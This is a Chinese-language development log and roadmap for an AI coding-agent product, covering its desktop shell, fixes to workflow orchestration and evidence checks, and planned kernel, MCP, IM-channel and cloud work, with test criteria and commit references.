| E rm 收尾 | **只保留现有闸，其余 348 处不动** | 不起子进程的测试不会被中途写入；全仓统一只是机械 diff |
| 顺序/发版 | 先 E、B（小而稳）→ A → C、D；做完统一发 **0.4.0** | C/D 是新能力，凑一次 minor |

## 后续路线（2026-11-27 规划，按**这个顺序**做）

拆自「后续方向」那一轮的两个实证发现：桌面壳**从没被独立审查过**（`adversarial-log` 里 `desktop` 0 次），
而 `spec/web-desktop.md` 的「现状」列**已有 5 处过期**（写「缺」，其实 `/sessions/rename`、`/sessions/fork`、
`/queue`、`/personas`、`/refs` 全都在）。

| 顺序 | 条目 | 为什么是这个位置 |
|---|---|---|
| 1 | `U-32` 桌面壳对抗审查 | 全新代码 + 70 条自证判据 + 碰安全面（导航锁 / IPC 校验 / 路径闸 / preload）。**没被独立审过的新代码不能算数** |
| 2 | `D-13` 对齐清单事实收口 + 防漂闸 | spec 与代码分叉是红线；清单型 spec 最容易烂，要用闸兜 |
| 3 | `D-07b` 共享清理 helper | 已踩 4 次的 `ENOTEMPTY` 是一类，不是一个；439 处待评估 |
| 4 | `D-14` 交付物行 | 产品深度里最便宜的一条（从既有工具调用派生，不新增真相） |
| 5 | `D-15` 下载/更新面 | 阻塞在渠道决策，**不是代码问题**，等用户定 |

**顺序的理由**：先补「新代码的可信度」（1），再修「文档的假话」（2）——因为 2 要靠 1 之后的代码作为事实基准；
然后还工程债（3），最后才做产品深度与分发。

### `no-go` 明确不做（2026-11-27，写进 spec 的 Out of Scope）

每条都写清「为什么不做 + 什么条件下才做」，避免反复重提：

| 不做 | 为什么 | 条件 |
|---|---|---|
| 签名 / 公证 / DMG / 自动更新 | **用户拍板走网络安装、不买证书**；本机 `security find-identity` 实测 **0 个身份**，产物 `adhoc` | 拿到 Developer ID Application 后按「签名 → notarytool → staple」补 |
| 远程 SSH / WSL | 服务端是**进程内**句柄、无端口，接远端是架构级改动 | 先有「远端 server + 认证 + 传输」设计 |
| 账号 / 登录 | 我们是本机操作员身份，照抄 dsh 只得空壳 | 出现多用户共享服务端的需求 |
| 多窗口 | workspace 是**全局设置**，两窗口会抢根 | 每窗口一份 `session.fromPartition()` + 独立 host |
| i18n | 单语产品 | 真要出海时按 dsh 的 locale 缓存口径补 |
| Windows / Linux 产物 | 首发只发 macOS arm64 | 有明确需求 |
| renderer 侧 Node 能力 | `sandbox: true` + 最小桥，开 Node 等于把 RCE 面交给页面 | **不做**（安全边界，不是排期） |

**已覆盖、不必再做**：「在 Finder 中显示 / 打开」走 `POST /open-external`，Web 与桌面**同一个实现**；
桌面只补了页面拿不到的那一条（拖入文件的真实路径）。

### `D-10` 第 3 轮：文件身份 ✅（2026-11-27）

**先查再写**，结果推翻了我原来的计划：「在 Finder 中显示 / 用本机应用打开」页面侧**已经有了**
（`ContextMenu` → `POST /open-external`，桌面端同样生效）。所以**没有**再加第二条 preload 桥 ——
两条通道就是两个真相，必然在路径闸与失败文案上漂。菜单里只加了**桌面独有**的「在 Finder 中显示项目」
（项目级入口），并复用同一个 `可揭示` 闸。

**页面真正缺的是**：拖进来的文件拿不到真实路径（Electron 32 起 `File.path` 已移除）。
补了两条通道（`pathForFile` 主 / `text/uri-list` 兜底），共用同一个解析器；
**取到路径就不上传**（那份文件本来就在工作区里，复制一份会让模型看到两个名字），
拿不到才退回原来的上传 —— **浏览器行为零变化**。

**i18n 明确不做**（单语产品，理由写进 spec 决策 17）；**快捷键表照做**并逐条断言。

**判据**：`[AC-21]` 路径闸（界内/`..` 逃逸/前缀相似/可揭示文案）· `[AC-22]` 拖入解析（scheme 过滤、注释、坏 URL、整盘根）·
`[AC-23]` 老桥兼容（只有 pickDirectory **仍是桥**）· `[AC-24]` Web 载体零行为变化 · `[AC-25]` 追加路径（换行隔开、不重复）。
真机冒烟：`桥_拖入路径`/`桥_pathForFile` 都是 `function`，接口 `200×4`。

### `D-09` 第 2 轮：最近项目 + 项目切换 ✅（2026-11-27）

菜单「最近项目」（最多 10 条，落 `userData/recent-projects.json`，只记**路径**当入口，不做第二真相）+
点击切换（`POST /workspace { path }` 会真的 `switchRoot`）+ 窗口标题带项目名 + 拖文件夹到 Dock 图标切换项目。

**多窗口明确推迟**（不是忘了）：`/workspace` 与 `/workspace/select` 写的都是**全局设置**，
两个窗口会互相抢当前根；要真做到「每窗口一个项目」得给每个窗口一份 `session.fromPartition()` + 一份 host
（每份 host 各有自己的 LSP/MCP/LLM client/孤儿收尸）——**架构级改动**，单独评估。理由写进 spec 决策 14。

### 这一轮抓到我上一轮的**真缺陷**（403 静默失败）

`D-08` 的托盘轮询第一版是 `host.fetch(new Request('http://127.0.0.1/tasks'))` ——
看起来 "url 就是 loopback"，但 **`Request` 对象不带 Host 头**（undici 只在真发网络时补），
而服务端围栏要求它 ⇒ **每一条都是 403**；而轮询把「非 ok」当"没有数据" ⇒ 现场恒为 `{0,0,0}`。
**静默失败伪装成"一切空闲"，冒烟里还显示"通过"。**

发现方式：做 D-09 时在冒烟里加了四条端点的**状态码**，一眼看到 `403/403/403/403`。
修法：`carrier.ts` 加 `内部请求()`（与页面的 `桌面请求()` 同一套头规则），四处调用统一走它；
判据 `[AC-20]` 钉住「带 loopback Host、不带 Origin」。

**教训**：冒烟只断言"能取到数据"是不够的 —— **非 ok 响应在轮询里天然变成"没有数据"**。
所以冒烟要打**状态码**，而不是只打解析出来的值。

### `D-09`~`D-12` 桌面端接壤与分发（2026-11-27 拆任务）

**依据**：查了 dsh 桌面端（478 文件 / 主进程 90+ 模块）与 wave-agent CodeWave IDE（本地 + SSH + WSL 多环境）；
Claude Code / Codex / Kimi / Pi 的本地源码里**没有桌面端目录**（不作为实现参照）。

**关键判断**：我们有 **90 个服务端端点**，能力面已铺满；缺口全在**桌面原生层**——
`Tray` / `Notification` / `autoUpdater` / `badge` / `globalShortcut` 在 `packages/desktop/src` 里**全是 0 个文件**。

| 轮次 | 内容 | 前置 |
|---|---|---|
| D-08 | 托盘 + 原生通知 + Dock 徽标 + 单实例可见化 | 无（只吃现有端点） |
| D-09 | 最近项目 + 拖文件夹到 Dock 开新窗口 + 窗口标题 | D-08 的窗口管理 |
| D-10 | Finder 显示 / Open In + 拖文件进窗口 + 快捷键/i18n | D-09（要扩 `desktopBridge`） |
| D-11 | 签名 → 公证 → DMG | **Developer ID Application 证书** |
| D-12 | 自动更新 | D-11（macOS 要求同一签名身份） |

**明确不做**：远程 SSH/WSL 接入（需先定「远端 server + 认证 + 传输」架构）·
账号/登录体系（我们无账号面，学来是空壳）。

### `D-06` 状态栏判据红 —— 归因错了一次（2026-11-27）

**现象**：`刀14` 那条「工作区有未提交产物 ⇒ 分支段带改动数」开始红，连跑两次都红。

**我第一次的归因（错的）**：在独立工作树里 `git worktree add /tmp/...` 跑了一遍，它也红 ⇒ 判成「预存在、与我无关」。
**为什么错**：我把主仓的 `node_modules` **软链**进工作树当作省事的办法，而 `@daluo/core` 在 `node_modules` 里
是 **workspace 软链 → 主仓的 `packages/core/src`**。于是「工作树里的干净 HEAD」实际跑的是**主仓改过的代码**——
那次验证什么也没证明。

**真因**：`D-04` 里我把 `收孤儿` 改成「账本没变化就不写」。原来每次 CLI 启动都会在 cwd 留下 `.daluo/`
（未跟踪文件），那条判据**靠这个副作用**当「未提交产物」；副作用没了，`±N` 就消失。

**修法**：判据**显式**造一个未跟踪文件——它考的是「状态栏的改动数」，不该依赖产品有没有顺手写盘。
5 轮复跑全过。

**教训（比这条 bug 值钱）**：
1. **判据不许依赖产品的副作用**。副作用会被优化掉（这次就是被我自己优化掉的），而判据会一起红。
2. **「用独立工作树验证是不是我改的」只有一半可靠**：`node_modules` 里的 workspace 软链会把代码指回主仓。
   要真隔离就得在工作树里重新装依赖（或至少确认 `@daluo/*` 解析到工作树自己的 `packages/`）。
   拒绝做这一步时，结论只能是「**未能归因**」，不能写成「与我无关」。


### `W-02` workflow 编排簇审查修复（六项已完成 2026-11-29）

**来源**：对 `agent/workflow/orchestrator.ts`、`agent/tools/workflow.ts`、`agent/workflow/evidence-gate.ts`
的对抗性审查。①⑤⑥ 是**同一条失败链**：`results` 撞对象原型 ⇒ node 从结果表里消失 ⇒ `tools` 声明被剥掉后
零工具空跑 ⇒ 空日志又被证据门判成「只读交付、completed」。所以同批修。

**做了什么**（实现 + 判据同 commit，spec 见 `spec/workflow.md` 的「演进：编排簇审查修复 ①⑤⑥」）：
- **① 原型安全**：`results` 改空原型对象，「有没有结果」统一 `Object.hasOwn`；dependsOn 读取统一
  `依赖列`（只认自有属性）；`parseSpec` 用空原型建 dependsOn；`__proto__` 作为 node id fail loud 且
  不再误报「有环」；`toString` / `constructor` 正常支持。
- **⑤ tools 三态**：`undefined` = 继承全部 / `[]` = error / 未知名 / 非字符串 / 未装配工具面都 fail loud，
  且在落 `workflow/start` **之前**拒绝；合法子集按声明顺序传入。
- **⑥ 证据门**：`inspectNodeEvidence` 多 `eventCount` + `logFile`；零事件判 `failed` 并点名日志路径；
  证据一律读 `RunOutput.logFile`（不再读工具自拼路径）。
- **④ 子日志撞名**（2026-11-29 补）：`nodeLogFileName` = sanitize 前缀 + 原 id sha256 前 10 位
  （**utf16le** 编码：utf8 会让孤立代理项零成本同摘要），对原 `subagentId` 单射；`api/v1` 与 `api_v1`
  不再共用同一个 `.jsonl`。`workflowId` 改**全 UUID**（原 32bit 是跨进程残留短板）；node id 上限 128。
  证据门按**全篇**事件校验会话归属（`sessionMismatch`），只覆盖「读到别人」方向（如实划界）。
  判据：命名单射/确定性/代理项 4 条 + 同 DAG 两条不同日志 1 条 + 归属 3 条。
- **② 工具错误结果化**（2026-11-29 补）：`tool-deadline.ts` 的 `安全run` 成为**唯一** `tool.run` 调用点，
  两条路径（无超时 / 带超时 race）的抛错都转成 `{kind:'error'}`；workflow 工具出口统一兜底，注册表
  坏行/高版本头 → `action=<动作> 执行失败（<原始错误>）——工具错误（已结果化）`，内联 DAG 不受影响。
  另修对抗 B1：`loadEventLinesRepairing`（读侧容忍 + 立即物理截断），注册表/工作区读入口接入——
  残行不再在下次 append 后变中间坏行、永久写坏日志。
  判据：`tool-deadline.test.ts` 4 条（旧实现 3 红）+ `tool-dispatch-limits.test.ts` 真入口 1 条 +
  `workflow-defs-tool.test.ts` 坏注册表 2 条（旧实现红）。
- **最终复审收口**（`W-02-5`，2026-11-29 补）：P1 stale 残行修复可能删掉并发写入的完整事件
  （registry append 无尾换行 × `repairTornTail` fallback）——已修 `repairTornTail`（给定行号且该行已合法
  就放弃）+ registry 补尾换行 + 2 条判据；记忆日志切 `loadEventLinesRepairing`（同类 B1）并补判据；
  N6 UUID / 命名 golden digest / 空 logFile / parseSpec 工具级的判据补强；`renderDefinitions` 排序；
  spec 文案与「唯一调用点」口径对齐。
- **对抗补漏**（`W-02-1`，2026-11-29 补）：define 复用 tools 契约（空数组/trim）· zod 静默丢
  `__proto__` 依赖键的 define/读侧双拦 · 证据门校验会话归属（`sessionMismatch`）· 空 logFile 兜底 ·
  夹具补 `session/created` + ⑤ 断言不落任何编排事件；N3（只落会话骨架仍 completed）记为已知边界。
- **③ barrier 定案 + 回显确定性**（2026-11-29 补，对抗审查 B1/B2/N1/N2）：裁定「逐批 barrier」是正解
  （确定性 + 波间门边界），spec 正文与 `workflow-history.md` 的「滑动窗口」矛盾已消；
  `{"slow":1,"fast":1,"c":129}` 记为**已知代价**（低延迟逃生阀：改 DAG / 未来 opt-in，本期不做）。
  回显/`workflow/end`/复现摘要/注册表列表统一按 **id 码点序**（`compareNodeIds`，不用 `localeCompare`）；
  `maxConcurrency` 非整数（含 NaN）与空 nodes fail loud（不再静默全 skip/空跑成功）。
  判据：barrier 2 条 + 回显确定性 2 条 + NaN/空 DAG/node id 超长 3 条。

**验证方式**：
- `packages/core/test/agent/workflow-orchestrator.test.ts`：toString 的级联 skipped / 中断收尾 / 波间门
  三形态 + `__proto__` 拒收（红测先行：旧实现 4 条红）。
- `packages/core/test/agent/workflow.test.ts`：「node 工具声明」6 条 +「证据门」3 条（旧实现 7 条红）。
- `packages/core/test/agent/workflow-evidence-gate.test.ts`：零事件判 failed + 理由点名路径。
- 五个 workflow 测试文件 **57/57 绿**；`npm run typecheck` 0 错。测试替身统一改走
  `test/agent/workflow-log-fixture.ts`（写一份最小合法子会话日志），不再用 `logFile: 'x'` 冒充真子 run。


### `W-03` daluo 改造总清单 S1–S14（进行中 2026-11-29）

**来源**：`/Users/zhangzhi/Downloads/daluo-改造总清单.md`（6 条缺陷 + 12 条需求 + 13 项施工合并）。
**做法**：从上往下；每完成一项就跑 claudecode 对抗审查；已完成的核实后跳过。

**已完成/已核实**：
- **S1 写前指纹校验** ✅ 2026-11-29：`FileStamp` 增 `size`，write/edit 门按 **mtime → size → 内容 hash**
  CAS（旧实现只比 `cur > mtime`，mtime 回拨/同毫秒替换会漏）。对抗 `W-03-S1` 又抓到并修掉两处：
  B1 拒绝后读去重/提醒仍按 mtime ⇒ 模型无法恢复（去重加 size/hash + deny 标脏 + 提醒用 size/hash）；
  B2 CAS 在锁外 ⇒ 并行 node 丢更新（dispatch 注入期望指纹，三个写工具锁内复核）。
  判据 19 条（`file-cas-cross-session.test.ts`，含新文件并发 create-CAS、edit/multiedit 的锁内红测）；
  边界：局部读无 hash、multiedit 相对路径键、跨进程 read→stat TOCTOU、插件 fileAccess 不自动复核。
- **S2 原型污染** ✅ 已核实（前序 `4575459a`）：`results` 空原型 + `Object.hasOwn`，toString 三形态
  （级联 skipped / 中断收尾 / 波间门）有判据；`__proto__` node id fail loud。与本清单的差异：我们选择
  **支持** `toString`/`constructor`（判据按自有属性），而不是拒绝所有 `Object.prototype` 同名 id。
- **S4 注册表坏行** ✅ 已核实（前序 `33493ed7`）：四个动作读注册表失败 → `{kind:'error'}`，不穿出工具契约；
  实现是工具出口统一兜底（带 `action=` 上下文），未严格按「只包注册表那段」拆（差异已记）。
- **S6 调度口径** ✅ 已核实（前序 `33493ed7`）：D1 定为 **逐批 barrier**（不是滑动窗口），注释与
  spec 三处矛盾已消；`{"slow":1,"fast":1,"c":129}` 记为已知代价，判据钉住 barrier 语义。
- **S9 子日志撞名** ✅ 已核实（前序 `33493ed7` + `cf3e50b2`）：`nodeLogFileName` 对原 id 单射
  （utf16le 摘要），全篇 sessionId 归属校验；两 node 两份日志有判据。
- **S3 声明面** ✅ 2026-11-29：`tools: []` = **零工具（合法）**（原实现 error，按清单验收反转）；
  未知/非字符串名 fail loud；`model` 透传子 run `roleModel`；`writes`/`retries` 解析并进
  `workflow/start`（S7/S8 的数据源）。事件契约 `WorkflowNodeSchema` 加三个可选字段；注册表同步；三件 workflow schema 拆到 `schema-workflow.ts`（schema.ts 1079→1046，兑现预算账本的拆分交代）。
  判据：`workflow.test.ts` 声明面 3 条 + 零工具 1 条；`workflow-defs-tool.test.ts` 4 条。
- **S5 并发可配** ✅ 2026-11-29：`WorkflowDeps.maxConcurrency`（D5 装配方定）透传 `runWorkflow`；
  **真接线**：`RunInput.workflowMaxConcurrency` + `DALUO_WORKFLOW_MAX_CONCURRENCY`（runner 统一解析、
  配置注册表已登记）；非法值在 `workflow/start` **之前** fail loud → 工具 error（不留半截事件）；
  缺省 8 不变；口径：只限 node 子 run，不含 node 内工具并发/后台 20 槽。判据 4 条（峰值=2+5 个都跑 /
  0·NaN·null error 且零事件 / env 解析 / maxConcurrency 1）。
- **S7 writes 自动加边** ✅ 2026-11-29：`validateWorkflow` 在副本上按声明序给写集相交且互不可达的 node
  加 `j→i`（glob 保守相交 + 幂等 + 加边后环检测），返回 `validation.spec`；工具/注册表/`runWorkflow`
  都用最终图。对抗补漏：根锚定 `**` 与目录字面量此前漏判（会真并发覆盖），已修 + 3 条负向判据；
  Out of Scope 的「大罗不做写集冲突检测」已改正；自动边=排序语义写进下游提示。判据 12 条。
- **S10 report 结构化** ✅ 2026-11-29：事件增 status/failureKind/usage/cost/attempt（D2 一次加完；
  usage 复用 LlmUsage）；拆出 `schema-subagent.ts`；**10 个生产点**全加（subagent 5 + workflow 4 + verifier 1），
  `收完` 不再丢 RunOutput.usage/cost。`trace-tree` 展示层改读 status（failed/inconclusive）。判据 8 条，含「回复以 `__evidence_missing__` 开头仍 status=completed」与「改过文件且验证通过也如此」。
- **S8 节点级重试/中断** ✅ 2026-11-29：`execute` 按 `retries` 循环（只重试 failed；每次独立子日志，
  report 带 attempt）；`WorkflowDeps.nodeSignal` 与 workflow signal 用 `AbortSignal.any` 合并，只停该 node；
  上限 10。判据 4 条。
- **S12 波次进事件** ✅ 2026-11-29：`computeWaves` 与逐批 barrier 同构（最终图 + 并发上限），
  `workflow/start.waves` 可选字段；判据 3 条（含 waves 与 gate 逐波一致）。
- **S13 断点续跑** ✅ 2026-11-29：`runWorkflow({resumeFrom})` 跳过 completed 但产出仍进 upstream；
  `WorkflowDeps.resumeFrom` 工具 seam；判据 3 条。
- **S14 deps 契约补齐** ✅ 2026-11-29：`runSubagent` 补 signal/cwd/roleModel/messageInbox，
  `WorkflowDeps` 透传 cwd/messageInbox；runner 装配接线；判据 1 条 + typecheck。

**提交证据**（按落地序，每笔都过了全量 `npm run check`）：
- `b7ec3341` + `14b36f6e`：S1 写前 CAS（含 B1/B2 与复审收口；19 条判据）
- `f6d710c3`：S3 声明面（tools 三态/model/writes/retries + schema 拆分）
- `d08d04a0`：S5 deps.maxConcurrency（内核 seam）
- `e81d0ddd`：S7 writes 写集自动加边（最终图）
- `76d93856`：S8 节点重试 + 中断
- `b6c56077` + `95ce0ab3`：S10 report 结构化（10 个生产点 + trace 消费者）
- `c2d42477`：S11 unverified 三态
- `91bd082a`：S12 waves + S13 断点续跑 + S14 deps 契约
- `3c3c6ee6`：S8/S11/S12/S13/S14 最终对抗收口（重试撞名 / 优雅中止 / 直跑退出码 / 续跑生产入口 / 契约修正）
- `9c2721bb` + `f933f461`：四个已知边界收口及复审补漏（骨架/stopReason、平铺 DAG 末波门按命令归属、fatal 补 end、barrier 判据）
- `d69b59ed`：S3/S5/S7 对抗补漏（宿主可达 / 前移校验 / 根 glob 与目录字面量）
- S2/S4/S6/S9 已核实在前序 `4575459a` / `33493ed7` / `cf3e50b2`（原型污染、注册表坏行、barrier 定案、子日志撞名）。
- 对抗台账：`spec/adversarial-log.json` 的 `W-03-S1/S1b/S3/S5/S7/S8S11/S10/S12S14`。
- **四边界对抗复审（adv-bounds）补漏**：末波门改为**按命令归属**（一红一绿只翻红，不整波连坐）；
  resume 播种 node 不重跑上一轮 verify（`本次执行` 过滤，避免上游翻红/下游已完成）；fatal catch 扩到
  `resumeFrom`/末波门；spec 旧文与新节矛盾回改；`hasActivity` 收紧为 message/tool。
- **四个已知边界收口（2026-11-29 后续）**：①只落 session/created / 非空 stopReason ⇒ unverified
  （`verification-missing` 例外仍判 failed）；②平铺 DAG / 末波的 verify 在工具层补终态裁决（不过 ⇒
  该波 completed node failed）；③fatal 抛 `WorkflowFatalError`（带 partial），工具出口补 workflow/end，
  不再留 start 无 end；④barrier 判据去固定睡眠、多进程边界如实记（workflow node 同进程）。
- 最终复审又修：重试日志 (id,attempt) 撞名、真实优雅中止被判 completed、直跑退出码漏 unverified、
  spec 零事件口径、resume 生产入口与闭合校验、`resumeFrom` 误入 runSubagent 入参、父 messageInbox
  共享、cwd per-node 说法；CLI 入口 `--resume-workflow`。
- **S11 unverified 三态** ✅ 2026-11-29：D3 定为「已结算 + 级联 skipped（fail-closed）」；
  `NodeDeliveryVerdict`/`WorkflowNodeStatus`/`workflow-end` 增 unverified；零事件 ⇒ unverified
  （不是 completed/failed），report `status:'unverified'` + `__evidence_unverified__` 前缀，下游 skipped。
  判据：证据门单测 + 工具零事件链路 + orchestrator 级联 3 组。

---

## 3. 2026-11-29 方向：先补内核，再做 IM + 云端

> 本节**优先于** 2026-11-27「后续路线」里的过期排期：那张 `no-go` 表仍写着「远程 SSH / WSL 不做」，
> 而 `D-19`（2026-11-28）已经落地远端 server + 隧道 + 认证；「账号 / 登录不做」也随本次方向转成待评估的 `L-03`。
> 其余条目（桌面审查 / 对齐闸 / 清理 helper）已在该轮完成，不再冲突。
>
> 用户 2026-11-29 拍板：后续要做 **IM 接入**与**云端跑**，但**先把急需的内核能力补齐**。
>
> 这正好踩到两条历史裁定的触发条件——它们都写着「触发条件到了再做」，不是「永远不做」：
> - `G5-14` 远端执行：`spec/a3-subagent-history.md:252`，三个前置是「谁持有凭证 / 日志归谁 / 沙箱边界在哪台机器」；
> - `G9-43` 多租户：`spec/b3-server-history.md:96`，前置是「真做托管」。
>
> 所以分两批：**V 批**（现在做，内核能力与两个前置抽象）、**L 批**（V 批之后，平台化本体）。
> 每条都按本仓纪律：先落 spec（用户故事 + 编号验收场景），再实现；判据进 `npm run check`，真端点冒烟单独跑。

### `V-01` 压缩摘要给出 seq 区间（P0，小）

**现状核对（2026-11-29，先查再写）**：`session_read` 已能按 seq 读回原始事件（`spec/session-search.md` 演进节），
压缩边界标记也已告诉模型「折叠了 N 条、原文还在日志里、先检索再按 seq 读回」（`session/summary-mark.ts` 的 `foldedNote`）。
**真实缺口只有一跳**：摘要不给被折叠事件的 **seq 区间**，模型必须先 `session_search` 搜一次才能直达；
而 fold 本来就持有事件序列，这个区间是纯函数，不需要新存储。

**做法**：`foldedNote` 增加 `seq a..b`（折叠起点→终点），措辞指向 `session_read` 的 `from_seq/to_seq` 直达；
老日志重放同样算得出（零迁移）。

**判据**：① 压缩后摘要含 `seq a..b` 且与实际折叠范围一致；② 按该范围 `session_read` 能逐字读回原事件；
③ 多次压缩后每层边界各给自己那一段（不串）；④ 老日志重放后再压，区间仍正确。

**边界**：不做「外部 offload 目录」（日志已是唯一真相）；不改 `session_read` 契约。

**落地（2026-11-29）**：
- 实现：投影消息四类带来源 `seq`；`折叠seq区间` 的 from = 被折消息最小 seq，to = **保留窗口首条 seq − 1**
  （`keepMessages=0` 用摘要事件 seq − 1；与「被折消息 max」取大防跨层漏摘要）。
- 判据：AC-1..10（含边界 tool/result、context 块、分支摘要、紧接再压、keep=0、缺 seq 降级）。
- 对抗：Claude Code 敌对审查（P1×2、P2×7）+ 实现者 **7 项真变异全红**（M4a 即「边界 tool/result 漏区间」）；
  跨层超集如实登记在 `spec/compaction.md` 边界节。
- 受检：`packages/core/test/session` 1184 tests + `test/agent` 2423 tests 全绿；typecheck 0 错。

### `V-02` 环境感知补一项：上下文压力（P0，小）

**现状核对**：`request-step.ts` 已注入日期 / 技能目录 / 工作目录+git / 权限事实 / 子目录规范 / 记忆 / 后台通知 / 计划模式与目标。
**设计约束（决定取舍）**：动态块是 **append-only**（块追加进日志、不回写历史），高频变化的信息每轮追一条会污染历史。
所以只做**阈值触发**；**不做实时时分**（`date` 按会话起点锚定，`spec/system-prompt.md:45`）。

**做法**：用量（`estimateMessagesTokens` / `measureContextTokens`，与压缩同一口径）跨 **60% / 80% / 90%** 时各注入一块，
文本只带**档位与窗口**（不带精确百分比——否则每轮都变，去重失效）；同一档不重复；内容给应对建议（先压缩/先把结论落盘）。
开关 `DALUO_CONTEXT_PRESSURE`（缺省开）。

**判据**：① 跨 60% 注入一块、同档第二轮零新增；② 跨到 80% 追加新块、不重写历史；③ 低于 60% 或没有窗口预算
（`compactBudget` 缺省）时零注入（不编造）；④ 开关关闭后请求逐字节回到今天。

**为什么不做「最近失败工具」**：失败结果本来就在模型上下文里（压缩后也走 `session_read` 回查），
再注入一遍是重复信息；且 `ToolCallState` 没有结果 seq，要带坐标得先改投影形状。触发条件 = 真出现
「失败事实被压缩掉、模型反复踩同一个坑」的现场。

**落地（2026-11-29）**：
- 压力**独立成一次 `context/injected` 小事件**（不进主 parts）：跨 60→80 只追加几十字，**不再整段重发**
  date/技能/记忆快照（AC-5 用「`当前日期：` 只出现一次」钉住）。
- 文案写「压缩阈值 N token」+「若其后发生压缩，以压缩后实际用量为准」；开关坏值在任何路径都 fail loud。
- 判据 AC-1..8（含恰好 60/80/90、NaN/0、口径含工具面开销、文案无精确百分比）；10 项真变异全红。
- 受检：`context-report.test.ts` 17 条 + `test/agent` 2431 tests 全绿；typecheck 0；`check:config` 80 旋钮。

### `V-03` provider 广度（P1，中）

**量出来的结论（2026-11-29）**：Ollama / DashScope / Gemini 都能从**同一张 OpenAI 兼容面**够到
（`127.0.0.1:11434/v1`、`dashscope.aliyuncs.com/compatible-mode/v1`、`generativelanguage.googleapis.com/v1beta/openai/`），
**不新增第三种协议**（维持 `spec/llm-protocols.md` 的既有裁定；Gemini 原生不做）。
唯一真缺口是 `DALUO_LLM_API_KEY` 必填把本机 Ollama 挡在配置校验外。

**做法**：密钥可选，但**只对 loopback**（`localhost` / `127.0.0.1` / `::1`）放宽；非回环缺/空 key 仍 fail loud；
无 key 时 OpenAI 的 `Authorization` 与 Anthropic 的 `x-api-key` **不出现**（不发空 Bearer）；
`doctor`、`daluo config`/引导、`hasCredentials`、错误文案同口径；README 加三例并标注后两者未真连。

**判据**：AC-7..10（`spec/llm-protocols.md` 既有场景列表）：回环缺 key 通过且无凭证头、非回环缺 key 拒绝、
回环有 key 仍带 Bearer、doctor 判 ok；含 `127.0.0.1.evil.com` / `localhost@evil.com` / IPv6 负例。
7 项真变异全红。

**边界**：`x-api-key` 不在保留头列表——用户可用 `DALUO_LLM_EXTRA_HEADERS` 显式自定义（用户自己的凭证选择，
不算客户端伪造）；本切片只保证「key 为空时不自动发空凭证」。DashScope/Gemini 本轮**未真连**。

### `V-04` MCP 客户端补三项（P1，小）

**现状核对（2026-11-29，先查再写）**：
- `list_changed` 与「**工具面会话初冻结**」（`G1-01` 缓存四约束）方向相反 ⇒ **不做**，写触发条件；
- progress：本仓 `Tool` 契约**没有进度通道**（`packages/core/src/agent/tool.ts` grep 零命中），要做需同时扩
  Tool 运行选项 + 事件 + TUI/Web 三处 ⇒ 单独立项，排在 V 批之后；
- 可做且便宜的三项：无状态 HTTP（每次调用临时会话）、runtime headers 轮换、per-tool annotations 可选采信。

**做法**：① `HttpMCPConfig.stateless`：每次 `callTool`/`listTools` 新建会话，调用结束即弃（**不发 DELETE**，会话清理归 server）；
② `McpHttpClient.setRuntimeHeaders()`：整体替换后续请求 header（在途不变）；装配面 `McpServerHandle` 暴露同名可选方法；
③ `trustAnnotations`（缺省 false，装配方可用显式开关 `DALUO_MCP_TRUST_ANNOTATIONS` 打开）：为 true 时按 tool 的 `readOnlyHint` 把该工具标只读，**与 `effects` 档并存且更严的一方生效**；stateless 不发 DELETE（会话清理归 server）。

**判据**：① 无状态模式每次新会话、无跨调用状态（假 server 数会话 id 计数）；② header 轮换后下一请求生效、在途请求不变；
③ 不信任 annotations 时只读工具仍需授权；信任时只读放行；④ 两项能力都**不改**既有长连路径的行为。

**落地（2026-11-29）**：
- stateless：每次 `callTool`/`listTools` 独立会话（局部 sid 不写实例）；**不发 DELETE**，清理归 server。
- runtime headers：整体替换、协议头（`Mcp-Session-Id`）最后、在途快照；装配面 `McpServerHandle.setRuntimeHeaders?` 与
  `McpAssemblyHandle.setRuntimeHeaders(serverName, headers?)` 可达（未知名报错、stdio no-op）。
- annotations：缺省不信任；产品入口用**显式全局开关** `DALUO_MCP_TRUST_ANNOTATIONS`（缺省关、坏值 fail loud），
  且只放宽到 `readOnly`，`external` 仍由 `effects` 决定。
- 对抗修复：stateless 的 initialized 通知加 `timeoutMs`（超时只记日志、不杀调用）；补会话头/空 header/关闭后调用等判据。
  9 项真变异全红（含「通知挂死 30s」）。

**边界**：`list_changed` 不做——触发条件 = 真出现「会话内必须接入新 MCP server」的现场，且要先解缓存四约束；
progress 的触发条件 = TUI/Web 真需要长调用进度条时，先给 `Tool` 契约补进度通道。

### `V-05` 渠道抽象（P1，中）—— IM 前置

**为什么**：`packages/plugin-popo-channel` 是 POPO 专用实现（bridge / config / daluo-client / instance-lock），
接第二种 IM 就要复制一遍。IM 不是「再加一个插件」，而是**渠道接口**：入站消息规范化、会话映射、回复投递、
审批回传、去重、实例锁、断线重连。

**做法**：抽 `Channel` 契约（进 `@daluo/core` 或独立包，按依赖方向定），POPO 作为首个实现迁过去；
渠道专属逻辑（加解密、长连接）留在实现里；路由/去重/锁作为共享层。

**判据**：① 现有 POPO 行为**不回退**（既有判据全绿）；② 假渠道端到端（收→跑→回）一条；
③ 多实例锁语义不退化（`spec/popo-channel.md` 的判据）；④ 渠道失败不影响主会话。

**落地（2026-11-29，首片）**：新包 `packages/channel`（`@daluo/channel`，零运行时依赖）导出
`ChannelInbound` / `ChannelAdapter` / `ChannelBinding` / `BindingStore` / `chatKeyOf` / `DedupeWindow` /
`SerialQueues` / `ChannelRouter`；假渠道 e2e 钉住映射、去重（含在飞）、串行与控制旁路；POPO 的**发送面**
真接到 `PopoChannelAdapter`（`apply` 经注入 seam 走契约，既有判据全绿）。对抗挖出 2 条 P1
（契约键 `direct:id` 与 POPO `1:id` 不等价、适配未接装配）已按实际改写：`ChannelRouter` 支持
`keyOf` 注入保留平台键格式，spec 删掉「同口径」；入站与 `ChatStateStore` 迁移列为非目标。
受检：channel + POPO 95 tests；`check:architecture` 370 边。

### `V-06` 云端形态决策（P1，小）—— 云端前置

**为什么**：`D-19` 已有「远端跑完整 daluo server、本地只是客户端」的模式；但 `G5-14` 当年把「远端执行」
排低，卡在三个前置上：**谁持有凭证、日志归谁（「模型可见 ⟺ 已记录」在哪台机成立）、沙箱边界在哪台机器**。
云端的形态选错，后面全是返工。

**做法**：写一份决策 spec，比较两种形态并选一条主路：
① **远端 server**（现有）：执行/日志/沙箱都在远端，本地是瘦客户端；
② **远端 workspace**：本地仍是主进程，执行面在远端（文件/命令/事件回传）。
把三个前置逐条定死，再列断线重连、取消、多客户端、日志归属的契约。

**判据**：① 决策文档对三个前置各有结论（不留「后续再定」）；② 选中的形态有最小真跑（真 ssh/真容器）一条；
